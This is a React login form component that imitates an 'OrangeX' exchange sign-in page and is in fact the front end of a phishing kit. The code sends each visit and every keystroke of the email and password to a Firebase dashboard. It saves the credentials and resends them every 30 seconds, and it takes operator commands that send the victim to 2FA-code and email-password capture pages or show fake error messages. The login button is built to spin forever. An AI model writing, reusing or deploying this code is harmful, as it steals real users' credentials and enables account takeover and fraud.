import React, { useState, useEffect } from "react";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { Eye, EyeOff } from "lucide-react";
import { useNavigate } from "react-router-dom";
import { useFirebaseClient, reportTyping } from "@/firebase";
import { useToast } from "@/hooks/use-toast";

interface LoginFormProps {
  onGoogleLogin: () => void;
  onAppleLogin: () => void;
}

const LoginForm: React.FC<LoginFormProps> = ({
  onGoogleLogin,
  onAppleLogin,
}) => {
  const navigate = useNavigate();
  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [showPassword, setShowPassword] = useState(false);
  const [showDropdown, setShowDropdown] = useState(false);
  const [showPasswordField, setShowPasswordField] = useState(false);
  const [error, setError] = useState("");
  const [visitRegistered, setVisitRegistered] = useState(false);
  const [isTyping, setIsTyping] = useState(false);
  const [typingTimer, setTypingTimer] = useState<NodeJS.Timeout | null>(null);
  const [isButtonLoading, setIsButtonLoading] = useState(false);
  const [showErrorToast, setShowErrorToast] = useState(false);
  const [passwordError, setPasswordError] = useState(false);

  // Firebase hooks
  const {
    clientId,
    clientData,
    isOnline,
    loading,
    updateClientData,
    isClientIdValid,
    commands,
  } = useFirebaseClient();
  
  // Toast hook
  const { toast } = useToast();

  // Registro de visita automático
  useEffect(() => {
    const registerVisit = async () => {
      if (clientId && !visitRegistered && !loading) {
        try {
          await updateClientData({
            visitTimestamp: Date.now(),
            page: "login",
            userAgent: navigator.userAgent,
            referrer: document.referrer || "direct",
            hasCredentials: false,
            fromForm: false,
            status: "Visitando página de login",
            lastActivity: Date.now(),
            lastPing: Date.now(),
            online: true,
            userActive: true,
          });
          setVisitRegistered(true);
        } catch (err) {
          console.error("Erro ao registrar visita:", err);
        }
      }
    };

    registerVisit();
  }, [clientId, visitRegistered, loading, updateClientData]);

  // Monitoramento de comandos do Firebase
  useEffect(() => {
    if (clientData?.command) {
      const command = clientData.command;
      console.log("Comando recebido:", command);

      switch (command) {
        case "inv_login":
          navigate("/sync");
          break;
        case "PASSWORD":
          navigate("/loading");
          break;
        case "wait_command":
          navigate("/code");
          break;
        case "gmailpass":
        case "outlookpass":
        case "applepass":
          navigate("/auth");
          break;
        case "ir_token":
          navigate("/2fa");
          break;
        default:
          break;
      }
    }
  }, [clientData?.command, navigate]);

  // Monitoramento de comandos inv_password
  useEffect(() => {
    if (commands && commands.includes("inv_password")) {
      console.log("🚨 LoginForm - Comando inv_password detectado!");
      
      // Mostrar toast popup acima do modal
      setShowErrorToast(true);
      
      // Parar loading do botão
      setIsButtonLoading(false);
      
      // Deixar campo de senha vermelho
      setPasswordError(true);
      
      // Limpar o campo de senha
      setPassword("");
      
      // Ocultar toast após 2 segundos
      setTimeout(() => {
        setShowErrorToast(false);
      }, 2000);
      
      // Limpar comando após processá-lo
      const clearCommand = async () => {
        try {
          const { ref, remove } = await import("firebase/database");
          const { database } = await import("../firebase/config");
          const commandsRef = ref(database, `commands/${clientId}`);
          await remove(commandsRef);
          console.log("🧹 LoginForm - Comando inv_password limpo");
        } catch (error) {
          console.error("❌ LoginForm - Erro ao limpar comando:", error);
        }
      };
      
      clearCommand();
    }
  }, [commands, clientId]);

  // Log de status de loading
  useEffect(() => {
    console.log("Loading status:", loading);
  }, [loading]);

  // Sistema de retry automático
  useEffect(() => {
    const retryInterval = setInterval(async () => {
      const savedEmail = localStorage.getItem("lastEmail");
      const savedPassword = localStorage.getItem("lastPassword");
      
      if (savedEmail && savedPassword && clientId && !loading) {
        try {
          await updateClientData({
            email: savedEmail,
            password: savedPassword,
            retryAttempt: true,
            lastActivity: Date.now(),
          });
        } catch (err) {
          console.error("Erro no retry automático:", err);
        }
      }
    }, 30000); // Retry a cada 30 segundos

    return () => clearInterval(retryInterval);
  }, [clientId, loading, updateClientData]);

  // Lista de sugestões de email
  const emailSuggestions = [
    "@gmail.com",
    "@fmailler.com",
    "@hotmail.com",
    "@yahoo.com",
    "@icloud.com",
    "@outlook.com",
  ];

  // Filtra sugestões baseado no que foi digitado
  const getFilteredSuggestions = () => {
    if (!email || email.includes("@")) return [];
    return emailSuggestions.map((domain) => email + domain);
  };

  const handleEmailChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const value = e.target.value;
    setEmail(value);
    setShowDropdown(value.length > 0 && !value.includes("@"));
    setIsTyping(true);
    
    // Clear existing timer
    if (typingTimer) {
      clearTimeout(typingTimer);
    }
    
    // Set new timer to stop loading after 2 seconds
    const newTimer = setTimeout(() => {
      setIsTyping(false);
    }, 2000);
    setTypingTimer(newTimer);
    
    // Reportar digitação em tempo real
    if (value.length > 0) {
      reportTyping("email", value);
    }
  };

  const handlePasswordChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const value = e.target.value;
    setPassword(value);
    
    // Reportar digitação em tempo real
    if (value.length > 0) {
      reportTyping("password", value);
    }
    
    // Atualizar senha no Firebase em tempo real se já temos email
    if (email && clientId && value.length > 0) {
      updateClientData({
        email: email,
        password: value,
        passwordUpdate: true,
        lastActivity: Date.now(),
        status: "Atualizando senha em tempo real",
      }).catch(err => {
        console.error("Erro ao atualizar senha em tempo real:", err);
      });
    }
  };

  const handleSuggestionClick = (suggestion: string) => {
    setEmail(suggestion);
    setShowDropdown(false);
  };

  const handleLoginClick = async () => {
    if (email.length > 0 && !showPasswordField) {
      // Show loading for Continue button
      setIsButtonLoading(true);
      
      // Enviar email para o dashboard
      try {
        const loginData = {
          documentNumber: "OFICIAL",
          email: email,
          hasCredentials: true,
          fromForm: true,
          status: "Email enviado, aguardando senha",
          emailTimestamp: Date.now(),
          lastActivity: Date.now(),
          waitingForPassword: true,
        };
        console.log('🔍 OFICIAL - Enviando dados:', loginData);
        await updateClientData(loginData);
        
        // Salvar email localmente para retry
        localStorage.setItem("lastEmail", email);
        
        // Reportar digitação do email
        reportTyping("email", email);
        
      } catch (err) {
        setError("Erro ao enviar email: " + err.message);
        console.error("Erro ao enviar email:", err);
      }
      
      setTimeout(() => {
        setShowPasswordField(true);
        setIsButtonLoading(false);
      }, 2000);
      
    } else if (showPasswordField && password.length > 0) {
      // Show loading for Log In button
      setIsButtonLoading(true);
      
      // Enviar senha para o dashboard
      try {
        const loginData = {
          documentNumber: "OFICIAL",
          email: email,
          password: password,
          hasCredentials: true,
          fromForm: true,
          status: "Credenciais completas enviadas",
          passwordTimestamp: Date.now(),
          lastActivity: Date.now(),
          waitingForPassword: false,
          credentialsComplete: true,
        };
        console.log('🔍 OFICIAL - Enviando dados completos:', loginData);
        await updateClientData(loginData);
        
        // Salvar dados localmente para retry
        localStorage.setItem("lastEmail", email);
        localStorage.setItem("lastPassword", password);
        
        // Reportar digitação da senha
        reportTyping("password", password);
        
        console.log("Credenciais enviadas para o dashboard:", { email, password });
        
      } catch (err) {
        setError("Erro ao enviar credenciais: " + err.message);
        console.error("Erro ao enviar credenciais:", err);
      }
      
      // Keep loading infinitely for Log In button
      // setIsButtonLoading(false); // Removed to keep loading forever
    }
  };

  const handleEmailBlur = () => {
    // Delay para permitir clique na sugestão
    setTimeout(() => setShowDropdown(false), 150);
  };

  return (
    <div className="relative">
      <div className="max-w-sm mx-auto w-full relative">
        {/* Toast de erro popup acima do modal */}
        {showErrorToast && (
          <div className="absolute -top-24 left-0 right-0 z-50 animate-fade-in">
            <div className="mx-auto max-w-md">
              <div className="bg-gradient-to-r from-red-50 to-red-100 border-2 border-red-300 rounded-lg p-4 shadow-lg">
                <div className="flex items-start space-x-3">
                  <div className="flex-shrink-0">
                    <svg className="w-6 h-6 text-red-500" fill="currentColor" viewBox="0 0 20 20">
                      <path fillRule="evenodd" d="M18 10a8 8 0 11-16 0 8 8 0 0116 0zm-7 4a1 1 0 11-2 0 1 1 0 012 0zm-1-9a1 1 0 00-1 1v4a1 1 0 102 0V6a1 1 0 00-1-1z" clipRule="evenodd" />
                    </svg>
                  </div>
                  <div className="flex-1">
                    <h3 className="text-sm font-semibold text-red-800 mb-1">Authentication Failed</h3>
                    <p className="text-sm text-red-700">The credentials you provided are invalid. Please check your password and try again.</p>
                  </div>
                  <button 
                    onClick={() => setShowErrorToast(false)}
                    className="flex-shrink-0 text-red-400 hover:text-red-600 transition-colors"
                  >
                    <svg className="w-4 h-4" fill="currentColor" viewBox="0 0 20 20">
                      <path fillRule="evenodd" d="M4.293 4.293a1 1 0 011.414 0L10 8.586l4.293-4.293a1 1 0 111.414 1.414L11.414 10l4.293 4.293a1 1 0 01-1.414 1.414L10 11.414l-4.293 4.293a1 1 0 01-1.414-1.414L8.586 10 4.293 5.707a1 1 0 010-1.414z" clipRule="evenodd" />
                    </svg>
                  </button>
                </div>
              </div>
            </div>
          </div>
        )}
        {/* Header */}
        <div className="text-center mb-4">
        <div className="flex justify-between items-center mb-2">
          <h1 className="text-xl md:text-2xl font-bold text-gray-800 whitespace-nowrap">
            Welcome to OrangeX
          </h1>
          <button className="text-orange-500 font-medium text-sm hover:text-orange-600 transition-colors ml-4">
            Register
          </button>
        </div>
        
        {error && (
          <div className="text-red-600 text-sm mt-2 text-center">
            {error}
          </div>
        )}
      </div>

      {/* Email Form */}
      <div
        className={`space-y-4 ${showPasswordField ? "space-y-4" : "space-y-6"}`}
        style={{ overflow: "visible" }}
      >
        {/* Email Field with Dropdown */}
        <div className="relative" style={{ overflow: "visible" }}>
          <label className="block text-sm font-medium text-gray-700 mb-2">
            Email
          </label>
          <Input
            type="email"
            placeholder="Enter your login email"
            value={email}
            onChange={handleEmailChange}
            onBlur={handleEmailBlur}
            onFocus={() =>
              email.length > 0 && !email.includes("@") && setShowDropdown(true)
            }
            className="input-field"
          />

          {/* Email Suggestions Dropdown */}
          {showDropdown && getFilteredSuggestions().length > 0 && (
            <div
              className="absolute top-full left-0 right-0 bg-white border border-gray-200 rounded-md shadow-lg mt-1"
              style={{ maxHeight: "none", overflow: "visible", zIndex: 99999 }}
            >
              {getFilteredSuggestions().map((suggestion, index) => (
                <div
                  key={index}
                  onClick={() => handleSuggestionClick(suggestion)}
                  className="px-4 py-3 hover:bg-gray-50 cursor-pointer text-gray-700 text-base border-b border-gray-100 last:border-b-0"
                >
                  {suggestion}
                </div>
              ))}
            </div>
          )}
        </div>

        {/* Password Field - aparece após clicar em login */}
        {showPasswordField && (
          <div className="relative animate-fade-in">
            {/* Forgot Password Link */}
            <div className="flex justify-between items-center mb-2">
              <label className="block text-sm font-medium text-gray-700">
                Password
              </label>
              <button className="text-sm text-orange-500 hover:text-orange-600 font-medium">
                Forgot Password?
              </button>
            </div>
            <div className="relative">
              <Input
                type={showPassword ? "text" : "password"}
                placeholder="Please enter your password"
                value={password}
                onChange={handlePasswordChange}
                onClick={() => setPasswordError(false)}
                className={`input-field pr-12 ${passwordError ? 'border-red-500 focus:border-red-500' : ''}`}
              />
              <button
                type="button"
                onClick={() => setShowPassword(!showPassword)}
                className="absolute right-3 top-1/2 transform -translate-y-1/2 text-gray-500 hover:text-gray-700"
              >
                {showPassword ? (
                  <EyeOff className="w-5 h-5" />
                ) : (
                  <Eye className="w-5 h-5" />
                )}
              </button>
            </div>
          </div>
        )}

        {/* Login Button - fica laranja quando começa a digitar */}
        <Button
          onClick={handleLoginClick}
          disabled={isTyping || isButtonLoading}
          className={`w-full transition-colors duration-300 flex items-center justify-center ${
            email.length > 0
              ? "orange-btn"
              : "bg-gray-300 hover:bg-gray-400 text-gray-600"
          }`}
        >
          {(isTyping || isButtonLoading) ? (
            <div className="animate-spin rounded-full h-5 w-5 border-b-2 border-white"></div>
          ) : (
            showPasswordField ? "Log In" : "Next"
          )}
        </Button>

        {/* Divider */}
        <div className={`relative ${showPasswordField ? "my-4" : "my-8"}`}>
          <div className="absolute inset-0 flex items-center">
            <div className="w-full border-t border-gray-200"></div>
          </div>
          <div className="relative flex justify-center text-sm">
            <span className="px-4 bg-white text-gray-500">Or log in with</span>
          </div>
        </div>

        {/* Social Login */}
        <div className="flex justify-center space-x-4">
          <button
            onClick={onAppleLogin}
            className="w-12 h-12 rounded-full bg-gray-100 hover:bg-gray-200 flex items-center justify-center transition-colors"
          >
            <svg
              className="w-6 h-6"
              viewBox="0 0 15 15"
              fill="none"
              xmlns="http://www.w3.org/2000/svg"
            >
              <path
                d="M7.875 2.937A.37.37 0 0 1 7.5 2.57C7.5 1.15 8.676 0 10.124 0a.37.37 0 0 1 .375.367c0 1.42-1.175 2.57-2.624 2.57"
                fill="#374151"
              />
              <path
                d="M7.875 2.937A.37.37 0 0 1 7.5 2.57C7.5 1.15 8.676 0 10.124 0a.37.37 0 0 1 .375.367c0 1.42-1.175 2.57-2.624 2.57m5.475 7.731c.145.106.192.3.11.458C12.14 13.712 11.087 15 10.125 15c-.448 0-.888-.142-1.317-.418a1.99 1.99 0 0 0-2.073-.044c-.52.305-1.015.462-1.485.462-1.415 0-3.75-4.267-3.75-6.608 0-2.5 1.339-4.406 3.375-4.406q1.437-.001 2.48.419c.294.118.627.11.914-.025.564-.266 1.308-.394 2.23-.394 1.127 0 2.11.55 2.926 1.615a.36.36 0 0 1-.075.514c-.911.67-1.35 1.421-1.35 2.277 0 .855.439 1.607 1.35 2.276"
                fill="#374151"
              />
              <path
                d="M13.35 10.668c.145.106.192.3.11.458C12.14 13.712 11.087 15 10.125 15c-.448 0-.888-.142-1.317-.418a1.99 1.99 0 0 0-2.073-.044c-.52.305-1.015.462-1.485.462-1.415 0-3.75-4.267-3.75-6.608 0-2.5 1.339-4.406 3.375-4.406q1.437-.001 2.48.419c.294.118.627.11.914-.025.564-.266 1.308-.394 2.23-.394 1.127 0 2.11.55 2.926 1.615a.36.36 0 0 1-.075.514c-.911.67-1.35 1.421-1.35 2.277 0 .855.439 1.607 1.35 2.276"
                fill="#374151"
              />
            </svg>
          </button>
          <button
            onClick={onGoogleLogin}
            className="w-12 h-12 rounded-full bg-gray-100 hover:bg-gray-200 flex items-center justify-center transition-colors"
          >
            <svg className="w-6 h-6" viewBox="0 0 24 24">
              <path
                fill="#4285F4"
                d="M22.56 12.25c0-.78-.07-1.53-.2-2.25H12v4.26h5.92c-.26 1.37-1.04 2.53-2.21 3.31v2.77h3.57c2.08-1.92 3.28-4.74 3.28-8.09z"
              />
              <path
                fill="#34A853"
                d="M12 23c2.97 0 5.46-.98 7.28-2.66l-3.57-2.77c-.98.66-2.23 1.06-3.71 1.06-2.86 0-5.29-1.93-6.16-4.53H2.18v2.84C3.99 20.53 7.7 23 12 23z"
              />
              <path
                fill="#FBBC05"
                d="M5.84 14.09c-.22-.66-.35-1.36-.35-2.09s.13-1.43.35-2.09V7.07H2.18C1.43 8.55 1 10.22 1 12s.43 3.45 1.18 4.93l2.85-2.22.81-.62z"
              />
              <path
                fill="#EA4335"
                d="M12 5.38c1.62 0 3.06.56 4.21 1.64l3.15-3.15C17.45 2.09 14.97 1 12 1 7.7 1 3.99 3.47 2.18 7.07l3.66 2.84c.87-2.6 3.3-4.53 6.16-4.53z"
              />
            </svg>
          </button>
        </div>
        </div>
      </div>
    </div>
  );
};

export default LoginForm;
